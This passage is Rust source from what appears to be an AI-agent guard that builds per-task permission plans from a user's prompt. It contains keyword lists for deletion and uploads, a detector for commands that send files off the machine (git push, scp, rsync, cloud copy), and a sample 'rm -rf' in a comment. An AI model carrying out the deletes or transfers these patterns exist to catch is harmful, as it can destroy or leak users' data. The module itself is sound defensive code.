//! Automatic permissions per task: what the person's own request allows an AI tool to do
//! without a question, worked out from that request alone.
//!
//! The plan is the set of Guard `Category`s a task needs. It can only make Guard mode
//! stricter: an action whose category is not in the plan is asked about (or refused in the
//! Strict profile) even where the profile would allow it quietly, and nothing in a plan ever
//! loosens what the profile asks about or refuses.
//!
//! Three rules keep it safe:
//!
//! - **Only the person's own words.** A plan is made from the prompt the person typed (the
//!   tool's prompt-submit hook), never from what the AI says, reads or runs.
//! - **Fixed lists.** The planner here and the local AI (`wardend::localai::plan`) both pick
//!   from [`KINDS`] and [`NEEDS`]. Reading secrets, changing the system, hidden commands and
//!   downloading and running programs are not on either list: no plan can ever contain them.
//! - **Smaller when unsure.** A word that is negated ("don't delete anything"), a word inside
//!   pasted code or quoted text, and the middle of a long paste do not add anything. A plan
//!   that is too small costs a question; one that is too big would cost a check.
//!
//! No I/O here, so the daemon and its tests decide the same way.
pub mod asked;
pub mod installs;

use std::collections::BTreeSet;

use serde::{Deserialize, Serialize};
use serde_json::Value;

use crate::event::Event;
use crate::guard::Category;

/// Kinds of work: the id, what it means (for the local AI), and how AgentWarden writes it.
pub const KINDS: &[(&str, &str, &str)] = &[
    ("website", "build or change a website or web app", "building a website"),
    ("program", "write or change a program, script or game", "writing a program"),
    ("fix", "find or fix a mistake, run tests, improve existing code", "working on existing code"),
    ("publish", "put a project online, release it, upload it", "publishing a project"),
    ("install", "install or set up software", "setting up software"),
    ("writing", "write or edit texts and documents", "writing texts"),
    ("data", "work with tables, numbers or data files", "working with data"),
    ("media", "work with pictures, sound or video", "working with pictures, sound or video"),
    ("files", "sort, rename, move, clean up or delete files", "tidying up files"),
    ("research", "look something up on the internet", "looking something up"),
    ("question", "only answer, explain, review or summarise", "answering a question"),
];

/// The kind of a task the fixed planner could not place: the smallest useful plan.
pub const OTHER: &str = "other";

/// Yes-or-no needs: the id, the question (for the local AI), the category a "yes" puts in
/// the plan (None: no category of its own), and how AgentWarden writes it.
pub const NEEDS: &[(&str, &str, Option<Category>, &str)] = &[
    ("changes_files", "create or change files in the project folder", None, "changing files in this project"),
    ("changes_files_elsewhere", "create or change files outside the project folder", Some(Category::OutsideProject), "changing files in other folders"),
    ("deletes_files", "delete files of the person", Some(Category::Delete), "deleting files"),
    ("installs_packages", "install packages, libraries or programs", Some(Category::Install), "installing packages"),
    ("visits_websites", "read websites it has to find first", Some(Category::UnknownSite), "visiting websites"),
    ("sends_data", "send files or data to a website or server (publish, upload, push, post)", Some(Category::Upload), "sending files or data to a website"),
    ("uses_connected_services", "change something in a connected service such as mail, calendar, chat or a database", Some(Category::McpAction), "making changes in connected services"),
];

/// Short words for the one line a person sees: (need id, when in the plan, when not).
const LINE: &[(&str, &str, &str)] = &[
    ("changes_files", "edit files in this project", "edits"),
    ("installs_packages", "install packages", "installing"),
    ("deletes_files", "delete files", "deleting"),
    ("sends_data", "upload or publish", "uploading"),
    ("visits_websites", "visit new websites", "new websites"),
    ("changes_files_elsewhere", "change files in other folders", "other folders"),
    ("uses_connected_services", "change connected services", "connected services"),
];

/// The key a plan's question uses for edits in the project, which have no category.
pub const EDITS: &str = "changes_files";

/// What a question says of a step the person's request does not name. One that says it does not
/// say it again in other words (`guard::words`).
pub const NOT_ASKED_FOR: &str = "not part of what you asked for";

/// Categories that are never part of any plan. The fixed rules alone decide about them.
pub const NEVER: [Category; 6] = [Category::Secrets, Category::System, Category::RunDownload, Category::Disguised, Category::SelfProtect, Category::Unexpected];

/// Whether a category can be in a plan at all.
pub fn plannable(c: Category) -> bool {
    NEEDS.iter().any(|n| n.2 == Some(c))
}

/// The need that puts a category in a plan.
pub fn need_of(c: Category) -> Option<&'static str> {
    NEEDS.iter().find(|n| n.2 == Some(c)).map(|n| n.0)
}

/// Where a plan came from.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "snake_case")]
pub enum Source {
    /// The fixed planner below: always, instant, on this PC.
    #[default]
    Fixed,
    /// The local AI narrowed it (`wardend::localai`).
    LocalAi,
    /// The person said yes to a step outside it ("allow for this task").
    You,
    // An opt-in cloud model would be one more source here, used exactly like `LocalAi`
    // (through `TaskPlan::narrowed`). It is not built.
}

impl Source {
    pub fn id(self) -> &'static str {
        match self {
            Source::Fixed => "fixed",
            Source::LocalAi => "local_ai",
            Source::You => "you",
        }
    }
}

/// The plan of one task of one session.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize, Default)]
#[serde(default)]
pub struct TaskPlan {
    /// The task's number in its session (1 for the first request with a task in it).
    pub n: u32,
    /// Who shaped it last.
    pub source: Source,
    /// One of [`KINDS`] or [`OTHER`].
    pub kind: String,
    /// Ids from [`NEEDS`] the task needs.
    pub needs: BTreeSet<String>,
    /// Ids the person allowed for this task by saying yes to a question.
    pub widened: BTreeSet<String>,
    /// Ids the local AI thinks the task needs and the fixed planner did not see. They are
    /// not in the plan: the question about such a step says so, and a yes adds it.
    pub proposed: BTreeSet<String>,
    /// Ids the person's own words rule out ("without installing anything"). What is usual work
    /// otherwise, like a package everybody knows, is asked about then.
    #[serde(skip_serializing_if = "BTreeSet::is_empty")]
    pub ruled_out: BTreeSet<String>,
}

impl TaskPlan {
    fn has(&self, need: &str) -> bool {
        self.needs.contains(need) || self.widened.contains(need)
    }

    /// Whether the plan holds a category. Never true for a category in [`NEVER`].
    pub fn allows(&self, c: Category) -> bool {
        need_of(c).is_some_and(|n| self.has(n))
    }

    /// Whether the person's words rule a category out, and no later ones allowed it.
    pub fn rules_out(&self, c: Category) -> bool {
        need_of(c).is_some_and(|n| self.ruled_out.contains(n) && !self.has(n))
    }

    /// Whether changing files in the project is part of the task.
    pub fn writes(&self) -> bool {
        self.has(EDITS)
    }

    /// The categories in the plan, in the fixed order.
    pub fn categories(&self) -> Vec<Category> {
        NEEDS.iter().filter(|n| self.has(n.0)).filter_map(|n| n.2).collect()
    }

    /// The kind in plain words: "working on existing code".
    pub fn kind_words(&self) -> &'static str {
        KINDS.iter().find(|k| k.0 == self.kind).map_or("this task", |k| k.2)
    }

    /// The kind in brackets after a sentence, " (working on existing code)", or nothing for a
    /// task the lists do not know.
    pub fn kind_note(&self) -> String {
        KINDS.iter().find(|k| k.0 == self.kind).map_or_else(String::new, |k| format!(" ({})", k.2))
    }

    /// "Installing packages is not part of what you asked for in this task (publishing a
    /// project)." `steps`: what lies outside the plan, in the words of [`NEEDS`].
    pub fn not_asked_for(&self, steps: &[&str]) -> String {
        let all = steps.join(" and ");
        let mut rest = all.chars();
        let first: String = rest.next().into_iter().flat_map(char::to_uppercase).collect();
        format!("{first}{} {} {NOT_ASKED_FOR} in this task{}.", rest.as_str(), if steps.len() == 1 { "is" } else { "are" }, self.kind_note())
    }

    /// Whether the local AI proposed a category that is not in the plan.
    pub fn proposes(&self, c: Category) -> bool {
        need_of(c).is_some_and(|n| self.proposed.contains(n))
    }

    /// The person said yes to a step outside the plan: its need is in the plan for the rest
    /// of this task. Only needs from [`NEEDS`]: secrets, system changes and the like stay
    /// with the fixed rules whatever the person answered once. True if the plan changed.
    pub fn widen(&mut self, need: &str) -> bool {
        if !NEEDS.iter().any(|n| n.0 == need) || self.has(need) {
            return false;
        }
        self.proposed.remove(need);
        self.widened.insert(need.to_string())
    }

    /// The same plan, narrowed by another planner (the local AI): what both found stays,
    /// what only the other found is proposed (asked about with one question), what only the
    /// fixed planner found is dropped. What the person allowed stays allowed.
    pub fn narrowed(&self, source: Source, kind: &str, needs: &[&str]) -> TaskPlan {
        let theirs: BTreeSet<String> = needs.iter().filter(|n| NEEDS.iter().any(|x| x.0 == **n)).map(|n| n.to_string()).collect();
        let kind = KINDS.iter().find(|k| k.0 == kind).map_or(self.kind.clone(), |k| k.0.to_string());
        TaskPlan {
            n: self.n,
            source,
            kind,
            needs: self.needs.intersection(&theirs).cloned().collect(),
            widened: self.widened.clone(),
            proposed: theirs.difference(&self.needs).filter(|n| !self.widened.contains(*n)).cloned().collect(),
            ruled_out: self.ruled_out.clone(),
        }
    }

    /// One line for the person: "For this task: edit files in this project. Asked first: unknown
    /// packages, bigger deletes, uploading, new websites, other folders, connected services."
    pub fn line(&self, strict: bool) -> String {
        let yes: Vec<&str> = LINE.iter().filter(|l| self.has(l.0)).map(|l| l.1).collect();
        // Work on files adds well-known packages and deletes a few files that are saved first,
        // and is not asked about that. In Strict it is, and where the request says "do not".
        let some_pass = |need: &str| !strict && self.writes() && !self.ruled_out.contains(need);
        let no: Vec<&str> = LINE
            .iter()
            .filter(|l| !self.has(l.0))
            .map(|l| match l.0 {
                "installs_packages" if some_pass(l.0) => "unknown packages",
                "deletes_files" if some_pass(l.0) => "bigger deletes",
                _ => l.2,
            })
            .collect();
        let allowed = if yes.is_empty() { "read files in this project".to_string() } else { yes.join(", ") };
        let mut s = format!("For this task: {allowed}.");
        if !no.is_empty() {
            s.push_str(&format!(" {} {}.", if strict { "Refused:" } else { "Asked first:" }, no.join(", ")));
        }
        s
    }
}

/// How a person asks for a need in a message, in words the planner understands: "delete
/// files" ("you can also delete files" adds deleting to the plan).
pub fn ask_for(need: &str) -> &'static str {
    LINE.iter().find(|l| l.0 == need).map_or("", |l| l.1)
}

// ---------------------------------------------------------------- the fixed planner

/// Words that turn the next few words into "not this": a negated need is left out.
const NOT: &[&str] = &["not", "don't", "dont", "never", "no", "without", "nothing", "avoid", "neither", "nor"];
/// How many words after a "not" it covers ("do not delete or move any file").
const NOT_REACH: usize = 4;

/// Patterns: words separated by spaces; a word ending in `*` matches by its start.
const KIND_WORDS: &[(&str, &[&str])] = &[
    ("publish", &["publish*", "deploy*", "release it", "release the", "release a", "release version", "go live", "put it online", "put online", "make it live", "ship it"]),
    ("install", &["install*", "set up", "setup", "configure*"]),
    ("files", &["tidy*", "clean up", "cleanup", "organi*", "renam*", "sort my", "sort the", "move the files", "move my", "duplicate files", "my files", "my folders", "my downloads"]),
    ("fix", &["fix*", "bug*", "debug*", "fail*", "broken", "crash*", "error*", "repair*", "test", "tests", "testing", "refactor*", "improv*", "optimi*", "lint*", "doesn't work", "does not work", "not working"]),
    ("website", &["website*", "web site*", "web app*", "webpage*", "web page*", "landing page*", "homepage*", "html", "css", "frontend", "front end"]),
    ("program", &["program*", "script*", "game*", "app", "apps", "application*", "function*", "cli", "implement*", "feature*", "class", "module*", "api", "endpoint*", "code"]),
    ("data", &["csv*", "spreadsheet*", "excel", "table*", "data", "dataset*", "chart*", "graph*", "statistic*", "database*", "sql"]),
    ("media", &["image*", "picture*", "photo*", "video*", "audio*", "sound*", "music", "mp3", "mp4", "png", "jpg", "jpeg", "resiz*", "thumbnail*"]),
    ("writing", &["essay*", "letter*", "article*", "blog*", "readme*", "document*", "docs", "story", "stories", "poem*", "proofread*", "translat*", "write up", "email draft"]),
    ("research", &["research*", "look up", "look it up", "find out", "search the web", "search online", "google", "browse*", "on the internet", "online"]),
    ("question", &["explain*", "what is", "what are", "what does", "what's", "whats", "how does", "how do", "how can", "why does", "why is", "why do", "tell me", "describe*", "summari*", "review*", "understand*"]),
];

/// What each kind needs to be done at all (the smallest usual way).
const KIND_NEEDS: &[(&str, &[&str])] = &[
    ("website", &["changes_files", "installs_packages"]),
    ("program", &["changes_files", "installs_packages"]),
    ("fix", &["changes_files"]),
    ("publish", &["changes_files", "sends_data"]),
    ("install", &["changes_files", "installs_packages"]),
    ("writing", &["changes_files"]),
    ("data", &["changes_files"]),
    ("media", &["changes_files"]),
    ("files", &["changes_files"]),
    ("research", &["visits_websites"]),
    ("question", &[]),
    (OTHER, &["changes_files"]),
];

/// Words that add one need, whatever the kind.
const NEED_WORDS: &[(&str, &[&str])] = &[
    ("changes_files", &["writ*", "edit*", "chang*", "updat*", "add*", "creat*", "make", "modif*", "replac*", "insert*", "generat*", "save", "rewrit*", "convert*", "build*"]),
    ("changes_files_elsewhere", &["desktop", "documents folder", "my documents", "downloads folder", "home folder", "other folder*", "another folder", "other project*", "another project", "outside the project", "outside this project"]),
    ("deletes_files", &["delet*", "eras*", "wipe*", "clean up", "cleanup", "get rid of", "rm", "purge*", "prune*", "remove the files", "remove files", "remove the folder", "remove folders", "remove old", "remove the old", "remove unused", "remove the unused", "remove the dead", "dead code", "unused files"]),
    ("installs_packages", &["install*", "upgrad*", "dependenc*", "set up", "setup", "npm i", "pip", "running on my machine", "running locally", "get it running", "get this running", "build is broken"]),
    ("visits_websites", &["look up", "look it up", "search the web", "search online", "online", "internet", "browse*", "the web", "google", "download*", "fetch*", "visit*"]),
    ("sends_data", &["publish*", "upload*", "deploy*", "push*", "send", "sends", "share it", "share the", "submit*", "post it", "post the", "go live", "put it online", "put online", "pr", "prs", "pull request*", "merge request*", "for review", "to github", "ship it", "ship this"]),
    ("uses_connected_services", &["email*", "e-mail*", "mail", "gmail", "outlook", "calendar*", "slack", "jira", "notion", "linear", "database*", "pull request*", "github issue*", "ticket*", "connected service*"]),
];

/// Of a long request only the start and the end are read: that is where people say what
/// they want, and the middle is usually pasted text (a log, an error, a page).
const READ_START: usize = 600;
const READ_END: usize = 300;
/// A message with fewer words and no word from the lists has no task in it ("yes, go on").
const FEW_WORDS: usize = 6;

/// The person's request, reduced to what the planner reads: no pasted code, no quoted
/// lines, only its start and end, lower case, apostrophes made plain.
fn readable(text: &str) -> String {
    let mut kept = String::new();
    let mut in_code = false;
    for line in text.lines() {
        let t = line.trim_start();
        if t.starts_with("```") || t.starts_with("~~~") {
            in_code = !in_code;
            continue;
        }
        if in_code || t.starts_with('>') || line.starts_with("    ") || line.starts_with('\t') {
            continue;
        }
        // Inline code (`rm -rf x`) is something the person shows, not asks for.
        let mut inline = false;
        for c in line.chars() {
            if c == '`' {
                inline = !inline;
                kept.push(' ');
            } else if !inline {
                kept.push(c);
            }
        }
        kept.push('\n');
    }
    let chars: Vec<char> = kept.chars().collect();
    let part: String = if chars.len() <= READ_START + READ_END {
        chars.into_iter().collect()
    } else {
        let mut s: String = chars[..READ_START].iter().collect();
        s.push_str(" . ");
        s.extend(&chars[chars.len() - READ_END..]);
        s
    };
    part.to_lowercase().replace(['\u{2019}', '\u{2018}', '`'], "'")
}

/// The words of a request, with where a sentence ends (a "not" does not reach past it).
fn words(text: &str) -> Vec<String> {
    let mut out = vec![];
    let mut w = String::new();
    let mut chars = text.chars().peekable();
    while let Some(c) = chars.next() {
        if c.is_alphanumeric() || c == '\'' || c == '-' {
            w.push(c);
        } else {
            let in_a_name = !w.is_empty() && matches!(c, '.' | ':') && chars.peek().is_some_and(|n| n.is_alphanumeric());
            if !w.is_empty() {
                out.push(std::mem::take(&mut w).trim_matches(['\'', '-']).to_string());
            }
            // A comma does not end what a "not" covers: "don't publish, upload or delete".
            // Nor does the dot in a file name or a version ("sales.csv", "v1.2").
            if in_a_name {
                continue;
            }
            if c == '?' {
                out.push("?".into());
            } else if matches!(c, '.' | '!' | ';' | ':' | '\n') {
                out.push(".".into());
            }
        }
    }
    if !w.is_empty() {
        out.push(w.trim_matches(['\'', '-']).to_string());
    }
    out.retain(|w| !w.is_empty());
    out
}

fn word_matches(pattern: &str, word: &str) -> bool {
    match pattern.strip_suffix('*') {
        Some(start) => word.starts_with(start),
        None => word == pattern,
    }
}

/// Where a pattern occurs (the index of its first word), negated ones left out.
fn found(ws: &[String], pattern: &str) -> bool {
    let parts: Vec<&str> = pattern.split(' ').collect();
    (0..ws.len()).any(|i| {
        i + parts.len() <= ws.len()
            && parts.iter().enumerate().all(|(k, p)| word_matches(p, &ws[i + k]))
            && !negated(ws, i)
    })
}

/// Where a sentence ends: "." (also "!", ";", ":" and a new line) or "?".
fn is_end(w: &str) -> bool {
    w == "." || w == "?"
}

/// A "not" shortly before, in the same sentence.
fn negated(ws: &[String], i: usize) -> bool {
    ws[i.saturating_sub(NOT_REACH)..i].iter().rev().take_while(|w| !is_end(w)).any(|w| NOT.contains(&w.as_str()))
}

fn any(ws: &[String], patterns: &[&str]) -> bool {
    patterns.iter().any(|p| found(ws, p))
}

/// Question words: a sentence that starts with one asks, whatever it names ("why does it
/// delete files?", "how do I deploy this app?").
const QUESTION_WORDS: &[&str] = &["what", "what's", "whats", "why", "how", "where", "which", "who", "whose", "when", "is", "are", "does", "did"];
/// Asking words: a sentence that starts with one asks, unless it also asks for something
/// to be done ("explain the code and then fix the bug").
const ASKS: &[&str] = &["explain*", "describe*", "summari*", "summary", "tell", "review*", "understand*", "compare*", "show me", "help me understand", "walk me through"];
/// Words before what a sentence asks for, which say nothing themselves.
const POLITE: &[&str] = &[
    "please", "pls", "hey", "hi", "hello", "so", "ok", "okay", "now", "also", "and", "then", "but", "quick question", "question", "can you", "could you", "would you", "will you",
    "can u", "could u",
];
/// Words that ask for something to be done. One of them in a sentence makes it a task, even
/// when it starts like a question ("explain the code and then fix the bug"). A word right
/// after "the", "this", "my" and the like is a thing, not a doing ("how does the update work").
const DOING: &[&str] = &[
    "fix", "fixes", "fixing", "make", "makes", "add", "adds", "adding", "write", "writes", "rewrite*", "change", "changes", "changing", "create", "creates", "creating", "build",
    "builds", "building", "implement*", "update", "updates", "updating", "edit", "edits", "editing", "delete*", "remove", "removes", "removing", "install*", "uninstall*",
    "publish*", "deploy*", "upload*", "push", "pushes", "rename*", "move", "moves", "refactor*", "improve", "improves", "run", "runs", "set up", "setup", "convert*", "generate*",
    "replace*", "modify", "modifies", "insert*", "clean up", "tidy*", "organi*", "sort", "send", "sends", "commit*", "merge", "upgrade*", "configure*", "translate*", "proofread*",
    "resize*", "debug", "repair*", "optimi*", "save", "erase*", "wipe*", "download*", "email", "go ahead", "do it", "start", "continue",
];
/// Words after which a doing word names a thing.
const THING: &[&str] = &["the", "a", "an", "this", "that", "these", "those", "my", "your", "our", "its", "their", "his", "her"];
/// How a message that goes on with the task already planned starts ("also upload it").
const FOLLOW_UP: &[&str] = &[
    "also", "and also", "please also", "you can also", "you may also", "you can", "you may", "yes", "yeah", "yep", "ok", "okay", "sure", "fine", "go ahead",
    "go for it", "sounds good", "please do",
];

/// How a person lets the AI do what it has just proposed, without naming it ("ok do that").
const APPROVES: &[&str] = &["ok", "okay", "yes", "yeah", "yep", "sure", "go ahead", "go for it", "sounds good", "do it", "do that", "please do"];
/// Words that make such a message something else ("ok, thanks", "ok I see", "yes, but wait").
const NO_APPROVAL: &[&str] = &["thanks", "thank", "thx", "see", "got", "understood", "but", "wait", "stop", "later"];

/// Whether a message is a bare approval: it is short, starts like one, says "not" nowhere and
/// asks nothing.
fn approves(text: &str) -> bool {
    let ws = words(&readable(text.trim()));
    ws.len() <= 10 && APPROVES.iter().any(|p| starts(&ws, p)) && !ws.iter().any(|w| w == "?" || NOT.contains(&w.as_str()) || NO_APPROVAL.contains(&w.as_str()))
}

/// Whether a pattern occurs at the start of a word list.
fn starts(ws: &[String], pattern: &str) -> bool {
    let parts: Vec<&str> = pattern.split(' ').collect();
    parts.len() <= ws.len() && parts.iter().enumerate().all(|(k, p)| word_matches(p, &ws[k]))
}

/// The words after any number of polite words.
fn after_polite(mut ws: &[String]) -> &[String] {
    while let Some(p) = POLITE.iter().find(|p| starts(ws, p)) {
        ws = &ws[p.split(' ').count()..];
    }
    ws
}

/// Whether a sentence asks for something to be done (see [`DOING`]).
fn does(ws: &[String]) -> bool {
    DOING.iter().any(|d| {
        let parts: Vec<&str> = d.split(' ').collect();
        (0..ws.len()).any(|i| {
            i + parts.len() <= ws.len()
                && parts.iter().enumerate().all(|(k, p)| word_matches(p, &ws[i + k]))
                && !(i > 0 && THING.contains(&ws[i - 1].as_str()))
                && !negated(ws, i)
        })
    })
}

/// Whether a sentence (its words and how it ends) only asks: it starts with a question word,
/// or it starts with an asking word or ends in "?" and asks for nothing to be done. "What
/// does this function do?", "How do I deploy this app?" and "Can you review my README?"
/// only ask; "Can you fix the bug?" does not. Smaller when unsure: "What's wrong, can you
/// fix it?" only asks too, and the fix is then asked about once.
fn only_asks(sentence: &[String], ends_in_question: bool) -> bool {
    let ws = after_polite(sentence);
    if ws.is_empty() {
        return false;
    }
    QUESTION_WORDS.iter().any(|p| starts(ws, p)) || ((ASKS.iter().any(|p| starts(ws, p)) || ends_in_question) && !does(ws))
}

/// What the fixed planner reads in a message.
struct Read {
    plan: TaskPlan,
    /// The needs the message names itself (not those its kind of work brings).
    named: BTreeSet<String>,
    /// It starts the way a message that goes on with the task does ("also ...", "yes, ...").
    follows: bool,
}

fn read(text: &str) -> Option<Read> {
    let trimmed = text.trim();
    if trimmed.is_empty() || trimmed.starts_with('/') {
        return None;
    }
    let ws = words(&readable(trimmed));
    // Sentence by sentence: a sentence that only asks adds no work, whatever it names; a
    // look-up it asks for still counts as one.
    let mut kinds: BTreeSet<&str> = BTreeSet::new();
    let mut named: BTreeSet<String> = BTreeSet::new();
    let mut asked = false;
    // "Sounds good" is an answer, not work with sound.
    let answer = if starts(&ws, "sounds good") { 2 } else { 0 };
    for sentence in ws[answer..].split_inclusive(|w| is_end(w)) {
        let ends_in_question = sentence.last().is_some_and(|w| w == "?");
        let sentence: Vec<String> = sentence.iter().filter(|w| !is_end(w)).cloned().collect();
        if sentence.is_empty() {
            continue;
        }
        if only_asks(&sentence, ends_in_question) {
            asked = true;
            if any(&sentence, KIND_WORDS.iter().find(|k| k.0 == "research").map_or(&[][..], |k| k.1)) {
                kinds.insert("research");
            }
            continue;
        }
        kinds.extend(KIND_WORDS.iter().filter(|(_, p)| any(&sentence, p)).map(|(k, _)| *k));
        named.extend(NEED_WORDS.iter().filter(|(_, p)| any(&sentence, p)).map(|(n, _)| n.to_string()));
    }
    if asked {
        kinds.insert("question");
    }
    let counted = ws.iter().filter(|w| !is_end(w)).count();
    if kinds.is_empty() && named.is_empty() && counted < FEW_WORDS {
        return None;
    }
    // A need the request rules out anywhere is left out, even where the kind or another
    // word brings it ("set it up without installing anything"): smaller when unsure.
    let ruled_out = ruled_out(&ws);
    named.retain(|n| !ruled_out.contains(n));
    // The first kind found, in the order of `KIND_WORDS`, names the task; every kind found
    // adds what it needs: they are all the person's own words.
    let kinds: Vec<&str> = KIND_WORDS.iter().map(|k| k.0).filter(|k| kinds.contains(k)).collect();
    let kind = kinds.first().copied().unwrap_or(OTHER);
    let mut needs = named.clone();
    for k in kinds.iter().copied().chain((kinds.is_empty()).then_some(OTHER)) {
        if let Some((_, base)) = KIND_NEEDS.iter().find(|(id, _)| *id == k) {
            needs.extend(base.iter().map(|n| n.to_string()));
        }
    }
    // A plain question or look-up changes nothing unless the request says so itself.
    if kinds.iter().all(|k| matches!(*k, "question" | "research")) && !kinds.is_empty() && !named.contains(EDITS) {
        needs.remove(EDITS);
    }
    needs.retain(|n| !ruled_out.contains(n));
    let follows = FOLLOW_UP.iter().any(|p| starts(&ws, p));
    Some(Read { plan: TaskPlan { n: 0, source: Source::Fixed, kind: kind.to_string(), needs, ruled_out, ..Default::default() }, named, follows })
}

/// The fixed planner: the plan for a request, or None when the message holds no task
/// ("yes, go on", "thanks", a slash command): then the plan already made still holds.
pub fn plan_task(text: &str) -> Option<TaskPlan> {
    read(text).map(|r| r.plan)
}

/// What a message does to the plan a session already has.
#[derive(Debug, Clone, PartialEq)]
pub enum Next {
    /// Nothing: no task in it ("ok, do it", "thanks"), or nothing it names that is not
    /// already in the plan. The plan and the person's yeses stay.
    Keep,
    /// It goes on with the same task and names steps that were not in its plan ("also
    /// delete the old logs", "you can also install packages", or a reply that names no kind
    /// of work): they are added for the rest of the task, as the person's own. The yeses stay.
    Extend(TaskPlan),
    /// A new task with a plan of its own. The last task's yeses no longer count.
    New(TaskPlan),
}

/// The plan after a message from the person, given the plan the session has (None: its
/// first request). A message that names no kind of work, or that starts the way a follow-up
/// does ("also", "yes", "you can also"), goes on with the task: what it names is added to
/// the plan, with what that kind of work needs ("yes, please fix it" after a question), and
/// nothing is taken away. A bare approval after a question ("ok do that") adds editing the
/// project's files, which are saved first, and nothing else; under the `strict` profile it adds
/// nothing, because the message names no step. Any other request starts a new plan.
pub fn next(prev: Option<&TaskPlan>, text: &str, strict: bool) -> Next {
    let read = read(text);
    let Some(prev) = prev else { return read.map_or(Next::Keep, |r| Next::New(r.plan)) };
    let mut p = prev.clone();
    let mut changed = false;
    if let Some(r) = read {
        if r.plan.kind != OTHER && !r.follows {
            return Next::New(r.plan);
        }
        for n in if r.plan.kind == OTHER { &r.named } else { &r.plan.needs } {
            changed |= p.widen(n);
        }
    }
    // ("Also, don't add any dependencies." What the plan holds already stays.)
    for n in ruled_out(&words(&readable(text.trim()))) {
        changed |= !p.has(&n) && p.ruled_out.insert(n);
    }
    if !strict && matches!(prev.kind.as_str(), "question" | "research") && approves(text) {
        changed |= p.widen(EDITS);
    }
    if !changed {
        return Next::Keep;
    }
    p.source = Source::You;
    Next::Extend(p)
}

/// The needs a text names, but only after a "not".
fn ruled_out(ws: &[String]) -> BTreeSet<String> {
    NEED_WORDS.iter().filter(|(n, p)| *n != EDITS && p.iter().any(|p| negated_somewhere(ws, p))).map(|(n, _)| n.to_string()).collect()
}

/// The pattern occurs, but only after a "not".
fn negated_somewhere(ws: &[String], pattern: &str) -> bool {
    let parts: Vec<&str> = pattern.split(' ').collect();
    (0..ws.len()).any(|i| i + parts.len() <= ws.len() && parts.iter().enumerate().all(|(k, p)| word_matches(p, &ws[i + k])) && negated(ws, i))
}

// ---------------------------------------------------------------- steps the plan names

/// How much of a command is read here, in characters: as much as the fixed rules read.
const MAX_READ: usize = 100_000;

/// What a shell command sends away that Guard mode's fixed rules do not count as an upload
/// (they look for data sent to a website): pushing code to a server, making a repository,
/// a gist or a release online, copying files to another computer. None: nothing of that.
/// Text only, like the fixed rules; a script that does it out of sight is not seen. Of a very
/// long command only the start is read: that it cannot be checked to the end is a question of
/// the rules already.
pub fn sends_away(command: &str) -> Option<&'static str> {
    let lower = command.chars().take(MAX_READ).collect::<String>().to_lowercase();
    for seg in lower.split(['\n', ';', '|', '&', '(', ')', '{', '}']) {
        // A program named with its folder in quotes: `& 'C:\Program Files\Git\bin\git.exe' push`.
        let seg = seg.trim_start();
        let (quoted, rest) = match seg.chars().next() {
            Some(q @ ('"' | '\'')) => match seg[1..].find(q) {
                Some(end) => (Some(seg[1..1 + end].to_string()), &seg[end + 2..]),
                None => (None, seg),
            },
            _ => (None, seg),
        };
        let words: Vec<String> = quoted.into_iter().chain(rest.split_whitespace().map(|x| x.trim_matches(['"', '\'', '`']).to_string())).filter(|x| !x.is_empty()).collect();
        let mut w: &[String] = &words;
        // What only starts the program: `sudo`, `VAR=value`, `nohup`.
        while w.first().is_some_and(|f| matches!(f.as_str(), "sudo" | "nohup" | "time" | "command" | "exec" | "env" | "." | "!") || (f.contains('=') && !f.starts_with('-'))) {
            w = &w[1..];
        }
        let Some(first) = w.first() else { continue };
        let name = first.replace('\\', "/");
        let name = name.rsplit('/').next().unwrap_or_default();
        let prog = [".exe", ".cmd", ".bat"].iter().find_map(|e| name.strip_suffix(e)).unwrap_or(name);
        // The arguments without options (and the values of options that take one).
        let args: Vec<&str> = w[1..].iter().map(String::as_str).collect();
        let plain = |takes_value: &[&str]| {
            let mut out = vec![];
            let mut skip = false;
            for a in &args {
                if std::mem::take(&mut skip) {
                    continue;
                }
                if a.starts_with('-') {
                    skip = takes_value.contains(a);
                    continue;
                }
                out.push(*a);
            }
            out
        };
        let has = |flag: &str| args.iter().any(|a| *a == flag || a.starts_with(&format!("{flag}=")));
        let found = match prog {
            "git" => plain(&["-c", "-C", "--git-dir", "--work-tree", "--namespace"]).first().is_some_and(|a| *a == "push").then_some("send this project's code to a server (git push)"),
            "gh" => {
                let p = plain(&["-r", "--repo", "-R", "-t", "--title", "-b", "--body", "-d", "--description", "-n", "--notes", "-s", "--source", "--remote", "-F", "--body-file"]);
                match p.as_slice() {
                    ["repo", "create", ..] if has("--push") => Some("put this project online as a new repository and send its code there"),
                    ["gist", "create", ..] => Some("put files online as a GitHub gist"),
                    ["release", "create" | "upload", ..] => Some("put a release with its files online"),
                    ["pr", "create", ..] => Some("open a pull request with this project's changes online"),
                    _ => None,
                }
            }
            "scp" | "sftp" | "pscp" => Some("copy files to another computer"),
            "rsync" if args.iter().any(|a| !a.starts_with('-') && remote_target(a)) => Some("copy files to another computer"),
            "docker" | "podman" if plain(&[]).first() == Some(&"push") => Some("send a container image to a registry"),
            "rclone" if matches!(plain(&[]).first(), Some(&("copy" | "sync" | "move" | "copyto" | "moveto"))) => Some("copy files to cloud storage"),
            "aws" if matches!(plain(&[]).as_slice(), ["s3", "cp" | "sync" | "mv", ..]) => Some("copy files to cloud storage"),
            "gsutil" if matches!(plain(&[]).first(), Some(&("cp" | "rsync" | "mv"))) => Some("copy files to cloud storage"),
            "az" if args.iter().any(|a| a.starts_with("upload")) => Some("copy files to cloud storage"),
            _ => None,
        };
        if found.is_some() {
            return found;
        }
    }
    None
}

/// `host:path` or `user@host:path`, not a drive letter (`c:/x`).
fn remote_target(a: &str) -> bool {
    match a.find(':') {
        Some(i) => i > 1 && !a[..i].contains('/'),
        None => false,
    }
}

// ---------------------------------------------------------------- records

fn categories_in(v: Option<&Value>) -> Vec<Category> {
    v.and_then(Value::as_array).into_iter().flatten().filter_map(|c| serde_json::from_value::<Category>(c.clone()).ok()).filter(|c| plannable(*c)).collect()
}

/// The plain sentence for `guard.plan`, built from fixed words only (never from the
/// request, which is the person's but may hold pasted text).
pub fn sentence(e: &Event) -> Option<String> {
    if e.action != "guard.plan" {
        return None;
    }
    let d = &e.details;
    let mut plan = TaskPlan { kind: d.get("kind").and_then(Value::as_str).unwrap_or(OTHER).to_string(), ..Default::default() };
    for c in categories_in(d.get("categories")) {
        if let Some(n) = need_of(c) {
            plan.needs.insert(n.to_string());
        }
    }
    if d.get("writes").and_then(Value::as_bool).unwrap_or(false) {
